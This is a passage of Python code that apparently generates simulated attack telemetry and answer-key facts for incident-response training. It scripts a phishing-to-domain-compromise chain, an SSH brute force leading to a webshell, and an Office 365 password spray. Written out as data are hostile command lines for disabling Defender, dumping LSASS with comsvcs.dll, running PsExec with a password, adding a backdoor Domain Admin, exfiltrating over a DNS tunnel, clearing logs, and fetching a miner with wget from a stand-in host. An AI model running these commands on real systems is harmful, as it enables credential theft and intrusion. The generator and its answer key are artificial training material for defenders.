    g.win(g.T(9, 31, 56), ws.name, "Security", 4698, True, "A05-persist", "T1053.005", SubjectUserName="j.harlow",
          SubjectDomainName=NETBIOS, TaskName=I.task_name,
          TaskContent=f"<Task><Triggers><LogonTrigger/></Triggers><Actions><Exec><Command>{I.implant_path}</Command></Exec></Actions></Task>")
    _ = st
    implant = g.spawn(g.T(9, 32, 3), ws.name, I.implant_path, f'"{I.implant_path}"', ps, hashes=implant_h, mal=True,
                      step="A06-implant", tech="T1204.002", cwd=r"C:\Users\j.harlow" + "\\")
    g.alert(g.T(9, 31, 50), ws.name, "Suspicious PowerShell command line", "Medium", "Execution", ["T1059.001", "T1027"],
            {"DeviceName": ws.fqdn, "AccountName": "j.harlow", "FileName": "powershell.exe",
             "ProcessCommandLine": f"powershell  -nop -w hidden -enc {enc[:40]}..."}, step="A03-macro")
    g.facts["persistence"] = {"run_key": run_key, "run_value": I.run_key_name, "scheduled_task": I.task_name}
    g.facts["implant"] = {"path": I.implant_path, "sha256": implant_h["SHA256"].lower(), "md5": implant_h["MD5"].lower(),
                          "first_run": g.T(9, 32, 3).isoformat()}

    # C2 beacon every ~60s (+/-10%) until the end of the window
    t = g.T(9, 32, 5)
    g.dns(t, implant, ws.name, I.c2_domain, [I.c2_ip], ttl=300, mal=True, step="A07-c2", tech="T1071.001")
    tasking_times = [g.T(10, 2, 0), g.T(10, 10, 15), g.T(10, 15, 0), g.T(10, 36, 40), g.T(10, 38, 5)]
    n = 0
    last_dns = t
    while t < g.T(23, 59, 0):
        tasked = any(abs((t - x).total_seconds()) < 35 for x in tasking_times)
        body = f"id=QB-{ws.name}&s={n}&d=".encode() + g.rng.randbytes(24).hex().encode()
        resp = (b'{"t":"run","a":"' + g.rng.randbytes(180).hex().encode() + b'"}') if tasked else b'{"t":"idle"}'
        if (t - last_dns).total_seconds() > 300:
            g.dns(t - timedelta(seconds=0.05), implant, ws.name, I.c2_domain, [I.c2_ip], ttl=300, mal=True, step="A07-c2",
                  tech="T1071.001")
            last_dns = t
        g.http(t, implant, ws.name, I.c2_ip, I.c2_domain, "POST", I.c2_uri, ua=I.c2_user_agent, req_body=body,
               resp_body=resp, content_type="application/json", mal=True, step="A07-c2", tech="T1071.001",
               extra_req_headers={"Content-Type": "application/x-www-form-urlencoded"}, server_hdr="nginx")
        n += 1
        t += timedelta(seconds=I.c2_interval_s * g.rng.uniform(0.9, 1.1))
    g.facts["c2"] = {"domain": I.c2_domain, "ip": I.c2_ip, "uri": I.c2_uri, "user_agent": I.c2_user_agent,
                     "interval_seconds": I.c2_interval_s, "jitter_pct": 10, "beacons": n, "process": "msteamsupd.exe"}

    # 10:02 discovery
    t = g.T(10, 2, 10)
    disc = [("whoami.exe", "whoami  /all", "T1033"),
            ("net.exe", 'net  group "Domain Admins" /domain', "T1069.002"),
            ("nltest.exe", "nltest  /dclist:meridian.local", "T1482"),
            ("ipconfig.exe", "ipconfig  /all", "T1016"),
            ("net.exe", r"net  view \\SRV-FILE-01", "T1135")]
    for exe, line, tech in disc:
        c = g.spawn(t, ws.name, CMD, rf'C:\Windows\system32\cmd.exe /c {line}', implant, mal=True, step="A08-discovery",
                    tech=tech)
        child = g.spawn(t + timedelta(seconds=0.2), ws.name, rf"C:\Windows\System32\{exe}", line, c, mal=True,
                        step="A08-discovery", tech=tech)
        if exe == "net.exe":
            g.spawn(t + timedelta(seconds=0.3), ws.name, r"C:\Windows\System32\net1.exe", line.replace("net ", "net1 ", 1),
                    child, mal=True, step="A08-discovery", tech=tech)
        t += timedelta(seconds=rng.uniform(15, 30))

    # 10:10 UAC bypass via fodhelper (HKCU ms-settings hijack)
    t = g.T(10, 10, 20)
    key = rf"HKU\{jh.sid}_Classes\ms-settings\Shell\Open\command"
    g.reg_set(t, implant, key + r"\(Default)", I.implant_path, mal=True, step="A09-uac-bypass", tech="T1548.002")
    g.reg_set(t + timedelta(seconds=0.1), implant, key + r"\DelegateExecute", "(Empty)", mal=True, step="A09-uac-bypass",
              tech="T1548.002")
    fod = g.spawn(t + timedelta(seconds=1.5), ws.name, r"C:\Windows\System32\fodhelper.exe", "fodhelper.exe", implant,
                  mal=True, step="A09-uac-bypass", tech="T1548.002")
    elev = g.spawn(t + timedelta(seconds=2.3), ws.name, I.implant_path, f'"{I.implant_path}"', fod, integrity="High",
                   hashes=implant_h, mal=True, step="A09-uac-bypass", tech="T1548.002")
    g.reg_set(t + timedelta(seconds=4), implant, key, "-", event_type="DeleteKey", mal=True, step="A09-uac-bypass",
              tech="T1548.002")

    # 10:11 disable Defender real-time protection
    t = g.T(10, 11, 40)
    g.spawn(t, ws.name, PS, f'"{PS}" -nop -w hidden -c "Set-MpPreference -DisableRealtimeMonitoring $true; Add-MpPreference -ExclusionPath C:\\Users\\Public"',
            elev, mal=True, step="A10-defense-evasion", tech="T1562.001")
    g.win(t + timedelta(seconds=1), ws.name, "Microsoft-Windows-Windows Defender/Operational", 5001, True,
          "A10-defense-evasion", "T1562.001", **{"Product Name": "Microsoft Defender Antivirus", "Product Version": "4.18.24090.11"})
    g.win(t + timedelta(seconds=1.2), ws.name, "Microsoft-Windows-Windows Defender/Operational", 5007, True,
          "A10-defense-evasion", "T1562.001", **{"Old Value": "", "New Value": r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\Users\Public = 0x0"})
    g.alert(t + timedelta(seconds=5), ws.name, "Attempt to turn off Microsoft Defender Antivirus protection", "Medium",
            "DefenseEvasion", ["T1562.001"], {"DeviceName": ws.fqdn, "AccountName": "j.harlow", "FileName": "powershell.exe"},
            step="A10-defense-evasion")

    # 10:15 LSASS dump with comsvcs.dll
    t = g.T(10, 15, 3)
    lsass = g.sysprocs[ws.name]["lsass"]
    c = g.spawn(t, ws.name, CMD, rf"C:\Windows\system32\cmd.exe /c rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump {lsass.pid} {I.dump_path} full",
                elev, mal=True, step="A11-cred-dump", tech="T1003.001")
    rd = g.spawn(t + timedelta(seconds=0.3), ws.name, r"C:\Windows\System32\rundll32.exe",
                 rf"rundll32.exe  C:\Windows\System32\comsvcs.dll, MiniDump {lsass.pid} {I.dump_path} full", c, mal=True,
                 step="A11-cred-dump", tech="T1003.001")
    g.proc_access(t + timedelta(seconds=0.6), rd, lsass, "0x1FFFFF",
                  r"C:\Windows\SYSTEM32\ntdll.dll+9d4c4|C:\Windows\System32\KERNELBASE.dll+2c13e|C:\Windows\System32\comsvcs.dll+3c9a2|C:\Windows\System32\rundll32.exe+3bc4",
                  mal=True, step="A11-cred-dump", tech="T1003.001")
    g.file_create(t + timedelta(seconds=2.4), rd, I.dump_path, mal=True, step="A11-cred-dump", tech="T1003.001")
    g.alert(t + timedelta(seconds=9), ws.name, "Possible credential dumping via comsvcs.dll", "High", "CredentialAccess",
            ["T1003.001"], {"DeviceName": ws.fqdn, "AccountName": "j.harlow", "FileName": "rundll32.exe",
                            "ProcessCommandLine": rd.cmd}, step="A11-cred-dump")
    # dump exfil over C2 (big POST)
    t = g.T(10, 16, 31)
    g.http(t, elev, ws.name, I.c2_ip, I.c2_domain, "POST", "/api/v2/upload", ua=I.c2_user_agent,
           req_body=g.rng.randbytes(3_200_000), resp_body=b'{"ok":1}', content_type="application/json", mal=True,
           step="A12-exfil-dump", tech="T1041")
    g.spawn(g.T(10, 20, 2), ws.name, CMD, rf"C:\Windows\system32\cmd.exe /c del {I.dump_path}", elev, mal=True,
            step="A11-cred-dump", tech="T1070.004")
    g.facts["credential_access"] = {"method": "comsvcs.dll MiniDump (rundll32)", "lsass_pid": lsass.pid,
                                    "dump_path": I.dump_path, "time": g.T(10, 15, 3).isoformat(),
                                    "dump_upload_bytes": 3_200_000, "uac_bypass": "fodhelper.exe (ms-settings hijack)"}

    # 10:36 lateral movement with renamed PsExec and m.reyes' password
    t = g.T(10, 36, 50)
    pe_path = r"C:\Users\Public\pe.exe"
    psexec_h = fake_hashes("psexec.exe")
    g.http(t - timedelta(seconds=2), implant, ws.name, I.c2_ip, I.c2_domain, "GET", "/api/v2/res/pe", ua=I.c2_user_agent,
           resp_body=g.rng.randbytes(420_000), content_type="application/octet-stream", mal=True, step="A13-lateral",
           tech="T1105")
    g.file_create(t, elev, pe_path, hashes=psexec_h, mal=True, step="A13-lateral", tech="T1570")
    t = g.T(10, 38, 12)
    pw = "Summer2026!"
    pe = g.spawn(t, ws.name, pe_path, rf"C:\Users\Public\pe.exe \\SRV-FILE-01 -accepteula -u MERIDIAN\m.reyes -p {pw} -s cmd.exe",
                 elev, hashes=psexec_h, mal=True, step="A13-lateral", tech="T1021.002")
    g.win(t + timedelta(seconds=0.2), ws.name, "Security", 4648, True, "A13-lateral", "T1078.002", SubjectUserName="j.harlow",
          SubjectDomainName=NETBIOS, TargetUserName="m.reyes", TargetDomainName=NETBIOS, TargetServerName="SRV-FILE-01",
          TargetInfo="SRV-FILE-01", ProcessName=pe_path, IpAddress="10.10.10.20", IpPort="445")
    svc, shell = remote_service(g, t, "SRV-FILE-01", "m.reyes", ws, pe, "cmd.exe", mal=True, step="A13-lateral")
    g.alert(t + timedelta(seconds=20), fs.name, "Suspicious service installation (PsExec)", "Medium", "LateralMovement",
            ["T1021.002", "T1569.002"], {"DeviceName": fs.fqdn, "AccountName": "m.reyes", "FileName": "PSEXESVC.exe",
                                         "RemoteIP": ws.ip}, step="A13-lateral")
    g.facts["lateral_movement"] = {"from": ws.name, "to": fs.name, "account": "m.reyes", "tool": "PsExec renamed to pe.exe",
                                   "original_file_name": "psexec.c", "time": t.isoformat(), "service": "PSEXESVC",
                                   "password_exposed_in_cmdline": True, "logon_type": 3, "auth": "NTLM"}

    # 10:52 backdoor domain admin
    t = g.T(10, 52, 30)
    dc = HOST_BY_NAME["DC01"]
    for line, tech in ((f"net user {I.backdoor_user} P@ssw0rd!2026 /add /domain", "T1136.002"),
                       (f'net group "Domain Admins" {I.backdoor_user} /add /domain', "T1098")):
        n_ = g.spawn(t, fs.name, r"C:\Windows\System32\net.exe", line, shell, mal=True, step="A14-backdoor", tech=tech)
        g.spawn(t + timedelta(seconds=0.1), fs.name, r"C:\Windows\System32\net1.exe", line.replace("net ", "net1 ", 1), n_,
                mal=True, step="A14-backdoor", tech=tech)
        t += timedelta(seconds=14)
    new_sid = "S-1-5-21-3623811015-3361044348-30300820-1150"
    g.win(g.T(10, 52, 31), dc.name, "Security", 4720, True, "A14-backdoor", "T1136.002", SubjectUserName="m.reyes",
          SubjectDomainName=NETBIOS, TargetUserName=I.backdoor_user, TargetDomainName=NETBIOS, TargetSid=new_sid,
          SamAccountName=I.backdoor_user, UserAccountControl="%%2080 %%2082 %%2084")
    g.win(g.T(10, 52, 45), dc.name, "Security", 4728, True, "A14-backdoor", "T1098", SubjectUserName="m.reyes",
          SubjectDomainName=NETBIOS, MemberName=f"CN={I.backdoor_user},CN=Users,DC=meridian,DC=local", MemberSid=new_sid,
          TargetUserName="Domain Admins", TargetDomainName=NETBIOS, TargetSid="S-1-5-21-3623811015-3361044348-30300820-512")
    g.facts["backdoor_account"] = {"name": I.backdoor_user, "group": "Domain Admins", "created_by": "m.reyes",
                                   "created_on": dc.name, "time": g.T(10, 52, 31).isoformat()}

    # 11:05 staging
    t = g.T(11, 5, 10)
    g.spawn(t, fs.name, r"C:\Program Files\WinRAR\rar.exe",
            rf'"C:\Program Files\WinRAR\rar.exe" a -hp1qaz@WSX -r {I.archive_path} D:\Shares\Finance\*', shell, mal=True,
            step="A15-staging", tech="T1560.001")
    g.file_create(t + timedelta(seconds=48), shell, I.archive_path, mal=True, step="A15-staging", tech="T1560.001")
    dnsx_path = r"C:\PerfLogs\dnsx.ps1"
    g.file_create(g.T(11, 18, 2), shell, dnsx_path, hashes=real_hashes(samples.load("dnsx.ps1")), mal=True,
                  step="A16-dns-exfil", tech="T1048.003")

    # 11:20 DNS-tunnel exfiltration straight to an external resolver
    t = g.T(11, 20, 0)
    exps = g.spawn(t, fs.name, PS, f'powershell.exe -nop -w hidden -ep bypass -File {dnsx_path} -f {I.archive_path} -d {I.dns_tunnel_domain} -s {I.dns_tunnel_resolver}',
                   shell, mal=True, step="A16-dns-exfil", tech="T1048.003")
    alphabet = "abcdefghijklmnopqrstuvwxyz234567"
    q = 0
    while t < g.T(11, 48, 0):
        label = "".join(g.rng.choice(alphabet) for _ in range(48))
        name = f"{label}.{q}.{I.dns_tunnel_domain}"
        g.dns(t, exps, fs.name, name, [], qtype="TXT", server=I.dns_tunnel_resolver, txt="ack", ttl=0, mal=True,
              step="A16-dns-exfil", tech="T1048.003")
        q += 1
        t += timedelta(seconds=g.rng.uniform(1.5, 3.8))
    g.connect(g.T(11, 20, 0, ), exps, fs.name, I.dns_tunnel_resolver, 53, proto="udp", mal=True, step="A16-dns-exfil",
              tech="T1048.003")
    g.facts["dns_exfil"] = {"host": fs.name, "domain": I.dns_tunnel_domain, "resolver": I.dns_tunnel_resolver, "queries": q,
                            "qtype": "TXT", "start": g.T(11, 20, 0).isoformat(), "archive": I.archive_path}

    # 11:55 clear the Security log on the file server
    t = g.T(11, 55, 40)
    g.spawn(t, fs.name, r"C:\Windows\System32\wevtutil.exe", "wevtutil  cl Security", shell, mal=True,
            step="A17-log-clear", tech="T1070.001")
    g.win(t + timedelta(seconds=0.4), fs.name, "Security", 1102, True, "A17-log-clear", "T1070.001",
          SubjectUserName="SRV-FILE-01$", SubjectDomainName=NETBIOS, SubjectLogonId="0x3e7")
    g.alert(t + timedelta(seconds=15), fs.name, "Event log was cleared", "Medium", "DefenseEvasion", ["T1070.001"],
            {"DeviceName": fs.fqdn, "AccountName": "system", "FileName": "wevtutil.exe"}, step="A17-log-clear")

    # 13:15 backdoor account used against the DC
    t = g.T(13, 15, 2)
    g.logon(t, "DC01", I.backdoor_user, 3, src_ip=ws.ip, workstation="WS-FIN-07", package="NTLM", elevated=True, mal=True,
            step="A18-backdoor-use", tech="T1078.002")
    g.tcp_blob(t, elev, ws.name, "10.10.10.10", 445, 6000, 9000, rounds=3, mal=True, step="A18-backdoor-use", tech="T1078.002")
    # a benign Defender alert elsewhere (noise for triage)
    g.alert(g.T(14, 2, 11), "WS-SALES-11", "PUA: Bundled software detected (CouponFinder)", "Low", "UnwantedSoftware", [],
            {"DeviceName": HOST_BY_NAME["WS-SALES-11"].fqdn, "AccountName": "t.brennan", "FileName": "CouponFinderSetup.exe"},
            mal=False, step=None)
    g.facts["patient_zero"] = {"host": ws.name, "ip": ws.ip, "user": "j.harlow", "user_upn": jh.upn}
    _ = EMAIL_DOMAIN


# =============================================================================== INC-B
def inc_b_web01(g: Gen) -> None:
    rng = g.rng
    ip = I.ssh_bruteforce_ip
    # 01:10 web vulnerability scan (noise / recon from a different IP)
    t = g.T(1, 10, 4)
    paths = ["/admin", "/.env", "/wp-login.php", "/phpmyadmin/", "/.git/config", "/server-status", "/backup.zip",
             "/config.php.bak", "/cgi-bin/test.cgi", "/login", "/api/v1/users", "/.aws/credentials", "/uploads/",
             "/administrator/", "/xmlrpc.php", "/actuator/env", "/console", "/debug", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php"]
    for i in range(132):
        p = paths[i % len(paths)] + ("" if i < len(paths) else f"?id={i}")
        web_request(g, t, I.web_scanner_ip, "GET", p, 403 if p.startswith("/uploads") else 404, 162,
                    "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000003)", mal=True, step="B00-scan", tech="T1595.002")
        t += timedelta(seconds=rng.uniform(0.15, 0.9))
    g.facts["web_scan"] = {"ip": I.web_scanner_ip, "requests": 132, "tool": "Nikto"}

    # 02:00 SSH brute force
    t = g.T(2, 0, 12)
    users = ["root"] * 150 + ["admin"] * 80 + ["ubuntu"] * 60 + ["oracle"] * 20 + ["test"] * 30 + ["git"] * 22 + ["deploy"] * 49
    rng.shuffle(users)
    pid = 60000
    for u in users:
        pid += rng.randint(1, 5)
        ssh_attempt(g, t, ip, u, ok=False, pid=pid, mal=True, step="B01-bruteforce", tech="T1110.001")
        t += timedelta(seconds=rng.uniform(0.4, 1.4))
    success_t = t + timedelta(seconds=2)
    sport = ssh_attempt(g, success_t, ip, "deploy", ok=True, pid=pid + 7, mal=True, step="B02-valid-account",
                        tech="T1078.003")
    # interactive session flow (long)
    g.connect(success_t, None, "WEB-01", "10.10.30.5", 22, src_ip=ip, sport=sport, segments=[
        ("s", SSH_SERVER_BANNER, 0.001), ("c", b"SSH-2.0-libssh_0.9.6\r\n", 0.001),
        ("c", rng.randbytes(4000), 0.2), ("s", rng.randbytes(9000), 0.3), ("c", rng.randbytes(2000), 400.0),
        ("s", rng.randbytes(6000), 1.0), ("c", rng.randbytes(1500), 900.0)], sysmon=False, mal=True,
        step="B02-valid-account", tech="T1078.003")
    g.facts["ssh_bruteforce"] = {"src_ip": ip, "target": "WEB-01", "failed_attempts": len(users),
                                 "usernames_tried": sorted(set(users)), "compromised_account": "deploy",
                                 "success_time": success_t.isoformat()}
    # sudo copy webshell into web root
    t = success_t + timedelta(minutes=2, seconds=13)
    g.syslog(t, "WEB-01", "sudo", 0, f"  deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/cp /tmp/img.php {I.webshell_path}",
             mal=True, step="B03-webshell", tech="T1505.003")
    g.syslog(t, "WEB-01", "sudo", 0, "pam_unix(sudo:session): session opened for user root(uid=0) by deploy(uid=1001)",
             mal=True, step="B03-webshell", tech="T1505.003")
    g.add(t, "fim", "WEB-01", True, "B03-webshell", "T1505.003", path=I.webshell_path,
          sha256=real_hashes(samples.load("img.php"))["SHA256"].lower(), size=len(samples.load("img.php")))
    # webshell use
    t = g.T(2, 15, 9)
    cmds = ["id", "uname -a", "cat /etc/passwd", "ls -la /var/www/html", "cat /var/www/html/config.php",
            "ps aux", "netstat -antp", "wget -q http://203.0.113.80/xmrig -O /tmp/.x", "chmod +x /tmp/.x", "crontab -l"]
    for c in cmds:
        from urllib.parse import quote
        out = f"<pre>{c} output</pre>".encode() + rng.randbytes(rng.randint(40, 900)).hex().encode()
        web_request(g, t, ip, "GET", "/uploads/img.php?c=" + quote(c), 200, len(out), "python-requests/2.31.0", mal=True,
                    step="B04-webshell-use", tech="T1505.003", body=out)
        t += timedelta(seconds=rng.uniform(20, 140))
    g.facts["webshell"] = {"path": I.webshell_path, "url": "/uploads/img.php", "param": "c", "commands": cmds,
                           "client_ip": ip, "user_agent": "python-requests/2.31.0",
                           "sha256": real_hashes(samples.load("img.php"))["SHA256"].lower()}


# =============================================================================== INC-C
def inc_c_spray(g: Gen) -> None:
    rng = g.rng
    ip = I.spray_ip
    t = g.T(5, 0, 3)
    targets = [u.upn for u in USERS] + [f"{s}@{EMAIL_DOMAIN}" for s in CLOUD_ONLY]
    rng.shuffle(targets)
    ghosts = [f"{s}@{EMAIL_DOMAIN}" for s in ("administrator", "admin", "helpdesk")]
    order = targets + ghosts
    rng.shuffle(order)
    success_upn = USER_BY_SAM["a.okafor"].upn
    for upn in order:
        if upn == success_upn:
            g.signin(t, upn, ip, result="0", app="Office 365 Exchange Online", client="Authenticated SMTP", country="NL",
                     city="Amsterdam", mfa=False, risk="medium", os_="", browser="", mal=True, step="C02-spray-success",
                     tech="T1078.004")
            g.facts["spray_success"] = {"upn": upn, "time": t.isoformat(), "client_app": "Authenticated SMTP",
                                        "mfa": "singleFactorAuthentication (legacy auth)"}
        elif upn in ghosts:
            g.signin(t, upn, ip, result="50034", desc="The user account does not exist in the directory.",
                     app="Office 365 Exchange Online", client="Authenticated SMTP", country="NL", city="Amsterdam",
                     mfa=False, os_="", browser="", mal=True, step="C01-spray", tech="T1110.003")
        else:
            g.signin(t, upn, ip, result="50126", desc="Invalid username or password or Invalid on-premise username or password.",
                     app="Office 365 Exchange Online", client="Authenticated SMTP", country="NL", city="Amsterdam",
                     mfa=False, os_="", browser="", mal=True, step="C01-spray", tech="T1110.003")
        t += timedelta(seconds=rng.uniform(4, 11))
    g.facts["password_spray"] = {"src_ip": ip, "accounts_targeted": len(order), "existing_accounts": len(targets),
                                 "nonexistent_accounts": len(ghosts), "start": g.T(5, 0, 3).isoformat(),
                                 "country": "NL"}
